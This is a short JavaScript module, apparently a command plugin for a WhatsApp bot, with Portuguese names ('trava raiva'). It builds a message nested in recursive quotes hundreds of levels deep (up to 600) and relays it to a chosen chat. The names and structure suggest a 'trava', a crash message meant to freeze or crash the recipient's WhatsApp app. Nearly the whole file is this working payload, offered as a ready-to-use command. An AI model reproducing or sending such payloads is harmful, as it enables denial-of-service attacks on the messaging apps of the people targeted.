import { PREFIX } from "../../../config.js";
import { executarTrava, novoId, numero } from "../../../utils/travaLib.js";

const mod = {
  slug: "raiva",
  nome: "raiva",
  async run(sock, jid, opts = {}) {
    const niveis = Math.min(numero(opts, "niveis", 300), 600);
    const autor = sock.user.id;

    let interno = { conversation: "🦠 raiz" };

    for (let i = 0; i < niveis; i++) {
      interno = {
        extendedTextMessage: {
          text: "🦠 nível " + i,
          contextInfo: {
            stanzaId: novoId(),
            participant: autor,
            remoteJid: jid,
            quotedMessage: interno,
          },
        },
      };
    }

    await sock.relayMessage(jid, interno, { messageId: novoId() });
  },
};

export default {
  name: "raiva",
  description: "Citação recursiva em centenas de níveis.",
  commands: ["raiva", "trava-raiva"],
  usage: `${PREFIX}trava raiva --niveis 300`,
  handle: (ctx) => executarTrava(ctx, mod),
};